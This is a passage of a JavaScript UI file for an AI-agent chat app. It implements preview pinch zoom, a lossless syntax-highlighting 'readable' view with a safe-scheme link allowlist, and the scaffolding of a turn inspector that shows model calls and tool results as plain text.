    setTimeout(() => { if (previewLastTap === now) closePreview(); }, PREVIEW_TAP_MS);
  }
}

// iOS pinch. Safari does NOT hand a two-finger pinch over as two clean
// pointer streams — it claims the gesture as page zoom and reports it through
// WebKit's own gesturestart/gesturechange/gestureend, whose `scale` is the
// spread relative to the start of the gesture. So the pointer-pair path above
// (which is what Chrome and Android give) is not enough on the one device this
// feature exists for, and pinching there did nothing at all.
//
// preventDefault is half the point: without it Safari zooms the PAGE, leaving
// the app itself scaled up with no way back inside a standalone PWA.
let previewGestureFrom = null;

function previewGestureStart(event) {
  const box = previewBox();
  if (!box) return;
  event.preventDefault();
  previewGestureFrom = {
    state: previewState,
    // Where the fingers landed. gesturechange reports the CURRENT midpoint as
    // clientX/clientY, so the pair's travel is carried the same way as above.
    from: previewPoint(event, box.rect),
  };
}

function previewGestureChange(event) {
  const box = previewBox();
  if (!box || !previewGestureFrom) return;
  event.preventDefault();
  previewState = previewPinch(
    previewGestureFrom.state, event.scale || 1,
    previewGestureFrom.from, previewPoint(event, box.rect), box.view, box.natural,
  );
  previewPaint(false);
}

function previewGestureEnd(event) {
  if (event.preventDefault) event.preventDefault();
  previewGestureFrom = null;
  previewSnapshot();
  // A pinch that ended below fit springs back to it, the way letting go of an
  // over-pinched photo does everywhere else.
  const box = previewBox();
  if (box && previewState.scale <= 1.01) {
    previewState = { scale: 1, x: 0, y: 0 };
    previewPaint(true);
  }
}

function previewWheel(event) {
  const box = previewBox();
  if (!box) return;
  event.preventDefault();
  const scale = previewState.scale * (event.deltaY < 0 ? 1.15 : 1 / 1.15);
  previewState = previewZoomAt(
    previewState, scale, previewPoint(event, box.rect), box.view, box.natural,
  );
  previewPaint(false);
}

// A file name a chip cannot show in full, shortened from the MIDDLE. The end of
// a name is where it differs — IMG_4021 vs IMG_4022, "-final" vs "-final-2",
// and the extension — so a plain trailing ellipsis cuts off exactly what tells
// two files apart, which is what "the names are cut so I can't distinguish
// some of them" was about.
const NAME_MAX = 30;

function shortName(name, max = NAME_MAX) {
  name = String(name || "");
  if (name.length <= max) return name;
  const head = Math.ceil((max - 1) * 0.45);
  const tail = max - 1 - head;
  return `${name.slice(0, head)}…${name.slice(-tail)}`;
}


// ---- the dossier ---------------------------------------------------------
//
// [READABLE-START]
// A readable layer over the COMPLETE captured content (#354): the same bytes,
// shown so a human can read them — colour, real newlines, clickable links —
// and NOTHING else. It is a lens, never a rewrite: the raw toggle and copy/save
// always give the exact bytes back.
//
// The hard lines, each a test in tests/js/test_readable.js:
//   - No loss. For every lossless language (json-lex on malformed input, yaml,
//     markdown, plain) the concatenation of the pieces' text EQUALS the input,
//     character for character. Only valid JSON is reflowed (pretty-printed), and
//     even then every key and value survives — the raw toggle carries the bytes.
//   - No medium change. An image reference becomes a clickable LINK, never an
//     <img>; nothing is ever fetched or embedded.
//   - No acting on the owner's behalf. A link is clickable but opens only on a
//     click, in a new tab; only http/https/mailto are ever linkified — never the
//     aish-reply:// scheme that would submit a turn, nor javascript:/data:.
//   - Safe nodes only. The DOM renderer mints <span>, <a> and <mark>, each via
//     createElement + textContent; never innerHTML, never <img>/<button>/<script>.
//
// The pieces functions below are pure (no DOM), so the guarantees are unit-
// testable; `readableInto` is the one function that touches the document.

const RD_SAFE_SCHEME = /^(https?:|mailto:)/i;
// A URL or mailto inside plain text. Deliberately conservative: a trailing
// . , ) ] } ; : is punctuation, not part of the address.
const RD_URL_RE = /((?:https?:\/\/|mailto:)[^\s<>"'`]+[^\s<>"'`.,)\]};:!?])/g;

function rdSafeHref(url) {
  const u = String(url || "").trim();
  return RD_SAFE_SCHEME.test(u) ? u : null;
}

// Plain text -> pieces, with bare URLs made clickable. Lossless: the pieces'
// text concatenates back to the input exactly.
function rdLinkify(text, cls) {
  const out = [];
  let last = 0;
  const src = String(text);
  src.replace(RD_URL_RE, (match, _g, index) => {
    if (index > last) out.push({ cls, text: src.slice(last, index) });
    const href = rdSafeHref(match);
    if (href) out.push({ cls: "tok-link", text: match, href });
    else out.push({ cls, text: match });
    last = index + match.length;
    return match;
  });
  if (last < src.length) out.push({ cls, text: src.slice(last) });
  if (!out.length) out.push({ cls, text: src });
  return out;
}

// ---- JSON ------------------------------------------------------------------
// Valid JSON is pretty-printed from the PARSED value: real newlines, indented,
// string values shown with their escapes decoded (a "\n" inside a string
// becomes a real line break — that is what the byte means). Malformed or
// truncated JSON never throws and is never repaired: it falls to a lexical
// pass that colours the raw text in place, losslessly, so the break is visible.

function rdJsonString(value, out) {
  out.push({ cls: "tok-punct", text: '"' });
  // The decoded value, split on real newlines (from a decoded \n) so the string
  // reads across lines; URLs inside it become clickable.
  const parts = String(value).split("\n");
  parts.forEach((line, i) => {
    if (i) out.push({ cls: "tok-str", text: "\n" });
    for (const piece of rdLinkify(line, "tok-str")) out.push(piece);
  });
  out.push({ cls: "tok-punct", text: '"' });
}

function rdJsonValue(value, depth, out) {
  const pad = "  ".repeat(depth);
  const inner = "  ".repeat(depth + 1);
  if (value === null) { out.push({ cls: "tok-null", text: "null" }); return; }
  const t = typeof value;
  if (t === "number") { out.push({ cls: "tok-num", text: String(value) }); return; }
  if (t === "boolean") { out.push({ cls: "tok-bool", text: String(value) }); return; }
  if (t === "string") { rdJsonString(value, out); return; }
  if (Array.isArray(value)) {
    if (!value.length) { out.push({ cls: "tok-punct", text: "[]" }); return; }
    out.push({ cls: "tok-punct", text: "[\n" });
    value.forEach((item, i) => {
      out.push({ text: inner });
      rdJsonValue(item, depth + 1, out);
      out.push({ cls: "tok-punct", text: i < value.length - 1 ? ",\n" : "\n" });
    });
    out.push({ text: pad }, { cls: "tok-punct", text: "]" });
    return;
  }
  const keys = Object.keys(value);
  if (!keys.length) { out.push({ cls: "tok-punct", text: "{}" }); return; }
  out.push({ cls: "tok-punct", text: "{\n" });
  keys.forEach((key, i) => {
    out.push({ text: inner }, { cls: "tok-key", text: JSON.stringify(key) },
             { cls: "tok-punct", text: ": " });
    rdJsonValue(value[key], depth + 1, out);
    out.push({ cls: "tok-punct", text: i < keys.length - 1 ? ",\n" : "\n" });
  });
  out.push({ text: pad }, { cls: "tok-punct", text: "}" });
}

// Malformed/partial JSON: colour the raw text in place, lossless.
function rdJsonLex(text) {
  const out = [];
  const src = String(text);
  let i = 0;
  const push = (cls, s) => { if (s) out.push({ cls, text: s }); };
  while (i < src.length) {
    const ch = src[i];
    if (ch === '"') {
      let j = i + 1;
      while (j < src.length) {
        if (src[j] === "\\") { j += 2; continue; }
        if (src[j] === '"') { j += 1; break; }
        j += 1;
      }
      push("tok-str", src.slice(i, j));
      i = j;
    } else if (/[-\d]/.test(ch) && /[\d.eE+\-]/.test(src[i] || "")) {
      let j = i;
      while (j < src.length && /[-\d.eE+]/.test(src[j])) j += 1;
      push("tok-num", src.slice(i, j));
      i = j;
    } else if (/[a-z]/i.test(ch)) {
      let j = i;
      while (j < src.length && /[a-z]/i.test(src[j])) j += 1;
      const word = src.slice(i, j);
      push(word === "null" ? "tok-null" : /^(true|false)$/.test(word) ? "tok-bool" : "", word);
      i = j;
    } else if ("{}[]:,".includes(ch)) {
      push("tok-punct", ch); i += 1;
    } else {
      let j = i;
      while (j < src.length && !'"{}[]:,'.includes(src[j]) && !/[a-z\d-]/i.test(src[j])) j += 1;
      push("", src.slice(i, Math.max(j, i + 1)));
      i = Math.max(j, i + 1);
    }
  }
  return out;
}

function rdJson(text) {
  try {
    const value = JSON.parse(text);
    const out = [];
    rdJsonValue(value, 0, out);
    return out;
  } catch (_err) {
    return rdJsonLex(text);
  }
}

// ---- YAML (line-based, lossless) -------------------------------------------
function rdYaml(text) {
  const out = [];
  const lines = String(text).split("\n");
  lines.forEach((line, i) => {
    if (i) out.push({ text: "\n" });
    const hash = line.indexOf("#");
    const kv = line.match(/^(\s*(?:- )?)([^:#\s][^:]*)(:)(\s.*|)$/);
    if (hash === 0 || /^\s*#/.test(line)) {
      out.push({ cls: "tok-comment", text: line });
    } else if (kv) {
      out.push({ text: kv[1] }, { cls: "tok-key", text: kv[2] }, { cls: "tok-punct", text: kv[3] });
      for (const piece of rdLinkify(kv[4], "tok-str")) out.push(piece);
    } else {
      for (const piece of rdLinkify(line, "")) out.push(piece);
    }
  });
  return out;
}

// ---- Markdown (lossless: colour + clickable, markers kept) ------------------
// Nothing is removed — a link's [text](url) keeps every character and the url
// becomes clickable; an image's ![alt](url) is the same, a LINK never an image.
const RD_LINK_RE = /(!?)\[([^\]]*)\]\((\s*[^)\s]+)\)/g;

function rdInline(line, out) {
  const src = String(line);
  let last = 0;
  let m;
  RD_LINK_RE.lastIndex = 0;
  while ((m = RD_LINK_RE.exec(src)) !== null) {
    if (m.index > last) rdInlinePlain(src.slice(last, m.index), out);
    const bang = m[1];
    const label = m[2];
    const url = m[3];
    // A control on a browsed page (#364): render it as a chip — the label
    // alone, styled — so a control looks like a control in the trace and the
    // page reads the way it does in the chat, not as raw `[label](press:…)`
    // that scrolls its reference off the edge. This ONE token is lossy on
    // purpose (the reference is machinery, like a link's href); copy/save use
    // the raw segment text, so nothing is lost from what leaves the screen.
    if (/^\s*press:c\d+/.test(url)) {
      out.push({ cls: "tok-ctrl", text: label });
      last = m.index + m[0].length;
      continue;
    }
    const href = rdSafeHref(url.trim());
    // Every character kept: the brackets and parens are punctuation, the url is
    // the clickable part. An image is the SAME shape — a link, never an <img>.
    out.push({ cls: "tok-punct", text: `${bang}[` }, { cls: "tok-em", text: label },
             { cls: "tok-punct", text: "](" });
    if (href) out.push({ cls: "tok-link", text: url, href });
    else out.push({ cls: "", text: url });
    out.push({ cls: "tok-punct", text: ")" });
    last = m.index + m[0].length;
  }
  if (last < src.length) rdInlinePlain(src.slice(last), out);
}

// Bold/italic/inline-code, markers kept and dimmed, content styled; bare URLs
// linkified. Lossless.
function rdInlinePlain(text, out) {
  const re = /(`[^`]*`|\*\*[^*]+\*\*|__[^_]+__|\*[^*\s][^*]*\*|_[^_\s][^_]*_)/g;
  const src = String(text);
  let last = 0;
  let m;
  while ((m = re.exec(src)) !== null) {
    if (m.index > last) for (const p of rdLinkify(src.slice(last, m.index), "")) out.push(p);
    const tok = m[0];
    if (tok[0] === "`") {
      out.push({ cls: "tok-code", text: tok });
    } else {
      const mark = tok.startsWith("**") || tok.startsWith("__") ? 2 : 1;
      const cls = mark === 2 ? "tok-strong" : "tok-italic";
      out.push({ cls: "tok-punct", text: tok.slice(0, mark) },
               { cls, text: tok.slice(mark, tok.length - mark) },
               { cls: "tok-punct", text: tok.slice(tok.length - mark) });
    }
    last = m.index + m[0].length;
  }
  if (last < src.length) for (const p of rdLinkify(src.slice(last), "")) out.push(p);
}

function rdMarkdown(text) {
  const out = [];
  const lines = String(text).split("\n");
  let fence = null; // {lang} while inside a ``` block
  lines.forEach((line, i) => {
    if (i) out.push({ text: "\n" });
    const fenceOpen = line.match(/^(\s*```+)(.*)$/);
    if (fence) {
      if (fenceOpen) { rdFlushFence(fence, out); out.push({ text: "\n" }, { cls: "tok-punct", text: line }); fence = null; }
      else fence.lines.push(line);
      if (fence && i === lines.length - 1) rdFlushFence(fence, out);
      return;
    }
    if (fenceOpen) {
      fence = { lang: (fenceOpen[2] || "").trim().toLowerCase(), lines: [], marker: line };
      // The opening fence prints now; its inner lines are buffered and flushed
      // (highlighted by the fence language) when the block closes.
      out.push({ cls: "tok-punct", text: line });
      fence.emittedOpen = true;
      return;
    }
    const heading = line.match(/^(\s*#{1,6}\s)(.*)$/);
    const listmark = line.match(/^(\s*(?:[-*+]|\d+\.)\s)(.*)$/);
    if (heading) {
      out.push({ cls: "tok-head", text: line });
    } else if (listmark) {
      out.push({ cls: "tok-punct", text: listmark[1] });
      rdInline(listmark[2], out);
    } else {
      rdInline(line, out);
    }
  });
  return out;
}

// A fenced block that never closed: flush its buffered lines, highlighted by
// the fence language, so a truncated ``` block still reads (lossless).
function rdFlushFence(fence, out) {
  if (!fence.lines.length) return;
  const inner = fence.lines.join("\n");
  const lang = fence.lang === "yaml" || fence.lang === "yml" ? "yaml"
    : fence.lang === "json" ? "json" : "code";
  const pieces = lang === "json" ? rdJson(inner) : lang === "yaml" ? rdYaml(inner)
    : [{ cls: "tok-code", text: inner }];
  for (const piece of pieces) out.push(piece);
}

// Plain text that may hold inline control references (#364): a browse result
// is lang "auto", so it never went through the markdown link path — its
// `[label](press:cN·nonce)` controls showed as raw text with the reference
// scrolling off the edge, and next to a checkbox's row description the two
// were indistinguishable (the owner's "missing buttons"). Each control renders
// as the LABEL styled as a chip; the gaps are linkified as before. Lossy on
// the reference alone, on purpose — copy/save use the raw segment text.
const RD_CTRL_RE = /\[([^\]\n]+)\]\(press:c\d+[^)\n]*\)/g;
function rdPlain(text) {
  const src = String(text);
  if (src.indexOf("](press:c") < 0) return rdLinkify(src, "");
  const out = [];
  let last = 0;
  let m;
  RD_CTRL_RE.lastIndex = 0;
  while ((m = RD_CTRL_RE.exec(src)) !== null) {
    if (m.index > last) for (const p of rdLinkify(src.slice(last, m.index), "")) out.push(p);
    out.push({ cls: "tok-ctrl", text: m[1] });
    last = m.index + m[0].length;
  }
  if (last < src.length) for (const p of rdLinkify(src.slice(last), "")) out.push(p);
  if (!out.length) out.push({ cls: "", text: src });
  return out;
}

// ---- dispatch --------------------------------------------------------------
function rdPieces(text, lang) {
  if (lang === "auto") {
    const t = String(text).trim();
    if (t && (t[0] === "{" || t[0] === "[")) {
      try { JSON.parse(text); return rdJson(text); } catch (_e) { /* not json: plain */ }
    }
    return rdPlain(String(text));
  }
  if (lang === "json") return rdJson(text);
  if (lang === "yaml") return rdYaml(text);
  if (lang === "markdown") return rdMarkdown(text);
  return rdPlain(String(text)); // plain: linkify + control chips, lossless bytes
}

// The display string the pieces render to — what find searches, and what a
// lossless language reproduces from its input exactly.
function rdDisplay(pieces) {
  return pieces.map((p) => p.text).join("");
}

// The one DOM function: pieces -> nodes under `pre`, marking find hits. Every
// character reaches the DOM as textContent; a link is an <a> under the scheme
// allowlist with no auto-navigation, never an <img>.
function rdRenderInto(pre, pieces, query, marks, cap) {
  const q = String(query || "").toLowerCase();
  const limit = cap === undefined ? Infinity : cap;
  for (const piece of pieces) {
    const host = piece.href
      ? (() => {
          const a = document.createElement("a");
          a.className = "tok-link";
          a.href = piece.href;
          a.target = "_blank";
          a.rel = "noopener noreferrer nofollow";
          return a;
        })()
      : (() => {
          const span = document.createElement("span");
          if (piece.cls) span.className = piece.cls;
          return span;
        })();
    if (!q || (marks && marks.length >= limit)) {
      host.textContent = piece.text;
    } else {
      // Mark every hit inside this piece; a mark can split a piece, and both
      // stay textContent.
      const lower = piece.text.toLowerCase();
      let from = 0;
      let at = lower.indexOf(q);
      if (at === -1) {
        host.textContent = piece.text;
      } else {
        while (at !== -1) {
          if (at > from) host.appendChild(document.createTextNode(piece.text.slice(from, at)));
          const mark = document.createElement("mark");
          mark.className = "ss-hit";
          mark.textContent = piece.text.slice(at, at + q.length);
          host.appendChild(mark);
          if (marks) marks.push(mark);
          from = at + q.length;
          at = marks && marks.length >= limit ? -1 : lower.indexOf(q, from);
        }
        if (from < piece.text.length) host.appendChild(document.createTextNode(piece.text.slice(from)));
      }
    }
    pre.appendChild(host);
  }
}
// [READABLE-END]

// [STEP-SCREEN-START]
// The turn inspector (#352 slice 1): one turn, read back from /explain, one
// STEP at a time on a full-screen surface of its own. A step is one exchange
// across a boundary — a model call, a tool call — or something that happened
// between two of them; each has the PANES its kind has (Context / Response,
// Call / Result / Page, or one Event pane). A swipe (and the arrow keys) walks
// the TAPE: the next pane of this step, and past the last pane the next step's
// first (past the first, the previous step's last) — so one gesture reads
// context, response, next step. The header's ‹ › move a whole step and keep
// the pane by name where the next step has it.
//
// META IS STRUCTURE, NEVER TEXT. A pane interleaves two different things: the
// bytes of the exchange (a message, the reasoning, a tool's output — shown
// verbatim, monospace) and aish's own account AROUND them (headers, states,
// "reconstructed from…", truncation notes, gate verdicts). Concatenating the
// two made them indistinguishable — a reader could not tell whether a sentence
// was passed to the model or written by this screen — so a pane is a list of
// SEGMENTS: `text` (the payload, verbatim), `meta` (aish's account, drawn as a
// bordered block in the UI font) and `record` (a raw record, mono but tinted
// like meta). Copy and save join them; the eye never has to.
//
// Not #preview: its recognisers own pinch and pan, and a page of text is not a
// picture. Not a sheet: a sheet is a picker you browse, and this is a document
// you read, so it takes the whole screen.
//
// EVERY string here is set as TEXT, never as markup. The panes show the
// untrusted half of the machine — reasoning quotes fetched pages, a tool
// result is whatever a command printed, the page pane is a site's own console
// — and `renderMarkdown` mints a <button> that submits a turn from
// `[label](aish-reply://…)`, which is why it may never see any of it. A
// rendered mode is deferred (Part 4 of #352). Nothing from here is cached: the
// response is `no-store` and the service worker passes /explain through.
//
// What it draws comes from `explain.dossier()`'s `steps` list and the records
// it references by id. Where the dossier says a fact is an inference — a call
// attached to its round by file order, a tool message matched to its call by
// name — the pane says so in words, because a reader must never see inference
// wearing a record's clothes (docs/diagnostics.md).

// The one fact this surface shows: which dossier, which step, which pane.
// `ssShow` is the only path that moves it, and `ssClose` the only one that
// clears it — a half-applied step (new pane under an old title, a find count
// from the previous body) is the class of bug the single writer exists for.
let ssView = null;
// The open in flight (#409): the controller of the record fetch whose answer
// will paint this screen, and whether its placeholder is up. The placeholder
// is a STATE of this screen, not a box shown behind `ssView`'s back — it was
// once, and the ✕, Escape, a swipe down and the tap's own ways out all
// returned before hiding it, leaving the reader to leave the page. A close
// aborts the fetch and a newer open supersedes it; an answer lands only while
// its controller is still this one, so a late record never reopens or repaints
// a screen the reader has left.
let ssAbort = null;
let ssLoading = false;
// What the touch in flight was decided to be, recorded at the moment the axis
// is known (L5): "page" claims it for a step change, "scroll" yields it to the
// pane's own vertical scroll and nothing here reads it again.
let ssGesture = null;
let ssTouch = null;
let ssFind = { query: "", hits: 0, at: -1, marks: [] };
// The context pane opens on what CHANGED since the previous call; the whole
// context is one tap away, and this is that tap.
let ssWhole = false;
// The turn's findings (`explain.notes`), each resolved to a step index and the
// pane it cites, and which one is current — the full-screen navigator across
// "worth a look", the browser-find / IDE-Problems model. Not on the chat
// timeline: they are detail, and detail belongs where the detail is.
let ssFindings = [];
let ssFindingAt = -1;
// While the step screen is open on a RUNNING turn, poll the record so new
// steps become reachable without leaving the screen (#354 follow-up). `ssRef`
// is the turn id to re-fetch; the poll updates the counter and the reachable
// steps, never the pane you are reading.
let ssRef = "";
let ssPollTimer = null;
let ssPolling = false;
const SS_POLL_MS = 1500;

// How far a claimed swipe must travel to turn the step, and how strongly
// horizontal a move must be before it is claimed at all: a flick that is even
// slightly diagonal is a scroll that started sideways, not a page turn.
const SS_SWIPE_MIN = 56;
const SS_AXIS_LOCK = 1.6;
const SS_DECIDE_AT = 8;
// The sheet dismissal (the grabber/header drag), judged like a NATIVE sheet:
// position AND velocity AT RELEASE, not distance alone. A flick down past
// SS_SHEET_FLICK closes from any distance; any upward motion at release
// cancels even past the distance threshold (the sheet was brought back up,
// so it stays — the physical model); otherwise resting past SS_SHEET_DISMISS
// closes. Velocity is px/ms over the LAST move segment, and only when the
// finger was still moving at release — a move then a hold before lifting has
// rested (SS_SHEET_REST_MS), so its velocity is zero, exactly as a real sheet.
const SS_SHEET_DISMISS = 120;
const SS_SHEET_FLICK = 0.6;
const SS_SHEET_REST_MS = 80;
const SS_ARROW_FADE_MS = 2500;
// A body past this folds — max-height and a "show all" control. The whole text
// stays in the DOM: folded, never truncated, the same law the sheet had.
const SS_FOLD_CHARS = 20000;
// The readable layer (#354): payload shown coloured, pretty-printed and
// linkified by default; the toggle drops to the exact monospace bytes.
// Remembered per device. A segment past SS_READ_MAX stays raw (with a note),
// because colouring hundreds of KB on the main thread would jank.
const SS_READ_KEY = "aish-ss-read";
const SS_READ_MAX = 262144;
let ssReadable = true;
// Below this a body is a paragraph and "save as file" is furniture.
const SS_SAVE_MIN_CHARS = 2000;
// Every match is COUNTED; only this many are marked, and the label says so.
const SS_FIND_MAX_MARKS = 2000;

// The three states, on screen. A blank is what lets someone read "it was told
// nothing" off a log that predates the record, or off bytes deliberately
// purged, so each says which one it is.
const SS_STATE_WORDS = {
  not_recorded: "not recorded — the aish that wrote this log did not keep it",
  empty: "recorded, and there was none",
  purged: "recorded, then deleted",
  unreadable: "recorded, but the stored bytes are unreadable",
  fragments: "only a fragment was kept — this log predates the full record",
};
// What a knowledge step can say about the text it was injected as (#386,
// explain._reminder). `recorded` needs no words; `purged` is in SS_STATE_WORDS.
// `not_recorded` is two different logs, told apart by `why`: no brief at all,
// or a brief whose system half was not kept — neither has anything on record.
// `not_located` is reserved for a brief that HAS a system half of the wrong
// shape. `not_on_brief` (#396) is the two records disagreeing: the knowledge
// record names the message by digest and the brief has no part with it — a
// fact, with no cause named, and never a fallback to position.
const SS_REMINDER_WORDS = {
  not_recorded: "not recorded — the aish that wrote this log did not keep it",
  no_brief: "not recorded — no brief was written at this turn's first model call",
  system_not_kept: "not recorded — a brief was written at this turn's first model call, but the aish that wrote this log did not keep its system text",
  not_located: "on record, but this reader cannot tell which system part carried it — the brief does not have the shape the reminder is written in",
  not_on_brief: "the record names the message it was injected as, but the brief written at this turn's first model call has no system part with that digest — aish does not know why",
};
// How the reminder was joined to the brief (explain.REMINDER_BY_*): by the
// digest the knowledge record stamped (#396), or — on a log older than the
// stamp — by its position as the one part beside the standing prompt.
const SS_REMINDER_JOIN_WORDS = {
  brief_digest: "located by digest on this turn's brief — the record named the message",
  brief_position: "located by position on this turn's brief",
};
// How the provider carried the per-task reminder on the wire (#74,
// backends.SYSTEM_ROLE_POLICY, recorded on the brief as `options.system_role`).
// Only `all_system` is a system message as the model saw it; a `first_only`
// provider relabels it as a USER message, and saying "system message" there
// would describe an authority the model was never given.
const SS_REMINDER_ROLE_WORDS = {
  all_system: "the per-task system message that carried it",
  hoisted: "the per-task reminder that carried it — hoisted into the request's system parameter on this provider",
  first_only: "the per-task reminder that carried it — sent as a USER message on this provider, which keeps only the first system message (#74)",
};
// How the round grouping was arrived at. `recorded` needs no words; the other
// two do.
const SS_GROUPING_WORDS = {
  inferred: "round order inferred from the order the log was written — this log predates the by-id record",
  none: "this backend's loop records no model calls, so calls are listed without a round",
};
const SS_PLACEMENT_WORDS = {
  inferred: "attached to its model call by the order the log was written, not by a recorded id",
  none: "no recorded model call issued this call",
};
// Where a tool call's model-facing text was read from (explain.SHOWN_*). The
// two message joins are inferences and say so; a wrong text presented as
// "what the model saw" is the exact lie the inspector exists to prevent.
const SS_SHOWN_WORDS = {
  message_by_call: "the tool-role message this call's result was handed to the model as, joined by its call id — whole, including anything aish added to the result",
  step_output: "from the tool step's own output field — a preview the recorder capped; the whole output is not recorded yet",
  step_error: "from the tool step's own error field",
  message_by_order: "from the tool-role message record, matched to this call by tool name and order within its model call — the message carries no call id",
  message_by_name: "from the tool-role message record, matched by tool name as the only call of that tool in its model call — the message carries no call id",
  not_matched: "not matched — the record has no text that can be joined to this call (the message carries no call id)",
};
// The states of one blob of the exact request (explain._sent): what the store
// can say about the bytes a provider message, the tool menu or the hoisted
// system text were. "evicted" carries the date from `doc.sent.evicted_on`.
const SS_BLOB_WORDS = {
  recorded: "recorded",
  empty: "recorded, and there was none",
  not_recorded: "not recorded — the aish that wrote this log did not keep it",
  evicted: "evicted — the bytes of this chat's evidence were dropped",
  purged: "recorded, then deleted",
  never_stored: "never stored",
};
// What a fetch of one blob came back as (ssEvidence).
const SS_FETCH_WORDS = {
  evicted: "the bytes are gone: this chat's evidence was evicted",
  purged: "the bytes are gone: recorded, then deleted",
  error: "the bytes could not be read — the server did not answer, or this device is offline",
};
const SS_PANE_LABELS = {
  context: "Context", response: "Response", call: "Call", result: "Result", page: "Page", event: "Event",
};

function ssEl(tag, cls, text) {
  const node = document.createElement(tag);
  if (cls) node.className = cls;
  if (text !== undefined && text !== null) node.textContent = String(text);
  return node;
}

// A step's wall-clock duration, human-sized: sub-second in ms, under a minute
// in seconds, longer as m ss. Only steps that took real time (model calls,
// tool calls) carry `secs`; an event has none and the header shows just N of M.
function ssDur(secs) {
  const v = Number(secs);
  if (!Number.isFinite(v) || v < 0) return "";
  if (v < 1) return `${Math.round(v * 1000)}ms`;
  if (v < 60) return `${v.toFixed(1)}s`;
  const m = Math.floor(v / 60);
  return `${m}m${String(Math.round(v - m * 60)).padStart(2, "0")}s`;
}

// The same icon the chat trace uses for this kind of step, so a tool, a model
// call, an error and the rest read at a glance. traceSvg returns aish's own
// fixed SVG (no content), so setting it as innerHTML is safe.
function ssStepIcon(doc, step) {
  if (typeof traceSvg !== "function") return "";
  if (step.kind === "model_call") return traceSvg("thinking", "var(--purple)");
  if (step.kind === "tool_call") {
    const c = ssCallOf(doc, step);
    const meta = (typeof TOOL_META === "object" && TOOL_META[step.name]) || [step.name, "dot", "--dim"];
    const failed = c && (c.ok === false || (c.status && c.status !== "ok" && c.status !== "incomplete"));
    const name = failed ? "denied" : (step.name === "run_command" ? "command" : meta[1]);
    return traceSvg(name, failed ? "var(--red)" : `var(${meta[2]})`);
  }
  if (step.kind === "steering") return traceSvg("chat", "var(--blue)");
  if (step.kind === "harness") {
    const icon = (HARNESS_SOURCES[(step.record || {}).source] || ["inform"])[0];
    return traceSvg(icon, HARNESS_COLORS[icon]);
  }
  if (step.kind === "outcome") {
    const [icon, color] = outcomeView(step.record || {});
    return traceSvg(icon, color);
  }
  if (step.kind === "model_error") return traceSvg("denied", "var(--red)");
  if (step.kind === "model_switch") return traceSvg("chat", "var(--blue)");
  if (step.kind === "knowledge") return traceSvg("knowledge", "var(--yellow)");
  return traceSvg("dot", "var(--dim)"); // trim, retry, brief_changed
}

function ssN(n) {
  const v = Number(n);
  if (!Number.isFinite(v)) return "?";
  return String(Math.round(v)).replace(/\B(?=(\d{3})+(?!\d))/g, ",");
}

function ssJson(value) {
  try { return JSON.stringify(value, null, 2); } catch { return String(value); }
}

// ---- the record, fetched ------------------------------------------------

function dossierUrl(ref) {
  const url = new URL(BASE + "explain", location.href);
  url.searchParams.set("session", currentSession);
  if (ref) url.searchParams.set("turn", ref);
  if (token) url.searchParams.set("token", token);
  return url.toString();
}

// Resolves to the document, or rejects with an Error whose message is the
// sentence to put on screen (L7: a screen that cannot show the truth says so).
// Offline is the ordinary case — the transcript paints from the mirror while
// /explain cannot be served — and it is named as such rather than as a failure.
async function fetchDossier(ref, signal) {
  if (!currentSession) throw new Error("no chat is open");
  if (offlineViewing) {
    throw new Error("the server is needed to read this turn's record — this chat was painted from the offline copy");
  }
  let response;
  try {
    response = await fetch(dossierUrl(ref), { cache: "no-store", signal });
  } catch (err) {
    if (err && err.name === "AbortError") throw err;
    throw new Error("the record could not be read — this device may be offline");
  }
  if (!response.ok) {
    throw new Error(response.status === 404
      ? "there is no record of that turn in this chat's log"
      : `the record could not be read (${response.status})`);
  }
  return response.json();
}

// One blob of the exact request by digest (#352 slice 2). Never throws: the
// answer is a STATE the pane says in words — recorded (the bytes), evicted
// (410, the chat's evidence was dropped), purged (404, redacted or never
// written) or error (no answer at all) — because a blank where a message was
// is what lets someone read "it was told nothing" off a fetch that failed.
async function ssEvidence(session, digest, sig) {
  try {
    const url = new URL(BASE + "evidence/" + encodeURIComponent(session) + "/" + digest, location.href);
    url.searchParams.set("sig", sig || "");
    if (token) url.searchParams.set("token", token);
    const response = await fetch(url.toString(), { cache: "no-store" });
    if (response.status === 200) return { state: "recorded", text: await response.text() };
    if (response.status === 410) return { state: "evicted", text: "" };
    if (response.status === 404) return { state: "purged", text: "" };
    return { state: "error", text: "" };
  } catch (_err) {
    return { state: "error", text: "" };
  }
}

// ---- lookups by reference ------------------------------------------------

// An event step carries no `ref` at all, and every lookup tolerates that.
function ssThought(doc, step) {
  const ref = step.ref || {};
  return (doc.thought.calls || []).find((t) => t.model_call === ref.thought) || null;
}
function ssCallOf(doc, step) {
  const ref = step.ref || {};
  return (doc.did.calls || []).find((c) => c.call === ref.call) || null;
}
function ssCostOf(doc, step) {
  const ref = step.ref || {};
  return ((doc.context_cost || {}).calls || []).find((c) => c.model_call === ref.cost) || null;
}
function ssMessage(doc, index) {
  return index === null || index === undefined ? null : (doc.messages || [])[index] || null;
}
function ssMsgHead(m) {
  return `── message #${m.at} · ${m.role}${m.tool_name ? "/" + m.tool_name : ""} · ${ssN(m.chars)} chars`
    + (m.model_call === null ? " · no model-call stamp" : "")
    + (m.interim ? " · interim" : "")
    + (m.images ? ` · ${m.images} image(s)` : "");
}
// The exact request of this model call, where the `sent` record has it; and
// the one sent before it in this turn, for the delta.
function ssSentCall(doc, step) {
  const ref = step.ref || {};
  if (ref.sent === null || ref.sent === undefined) return null;
  return ((doc.sent || {}).calls || []).find((c) => c.model_call === ref.sent) || null;
}
function ssSentPrev(doc, call) {
  const earlier = ((doc.sent || {}).calls || []).filter((c) => c.model_call < call.model_call);
  return earlier.length ? earlier[earlier.length - 1] : null;
}
// The complete response of this model call (#355), read whole from the store.
function ssReceivedCall(doc, step) {
  const ref = step.ref || {};
  if (ref.received === null || ref.received === undefined) return null;
  return ((doc.received || {}).calls || []).find((c) => c.model_call === ref.received) || null;
}
function ssIssued(doc, step) {
  return (doc.steps || []).filter((s) => s.kind === "tool_call" && s.model_call === step.model_call);
}

// ---- pane segments: model call ---------------------------------------------
// A tiny builder for the segment list every pane is made of. `meta` is aish's
// own account (structure), `text` is the exchange's bytes verbatim, `rec` is a
// raw record. Nothing here decides how a segment LOOKS — ssPaintBody does.
function ssSegs() {
  const segs = [];
  return {
    segs,
    meta(...lines) { segs.push({ kind: "meta", text: lines.join("\n") }); },
    // PAYLOAD: verbatim bytes the model was sent or produced. Never reformat.
    text(t, lang) { segs.push({ kind: "text", lang: lang || "", text: t === undefined || t === null ? "" : String(t) }); },
    // A raw record (aish's structured account), pretty-printed JSON.
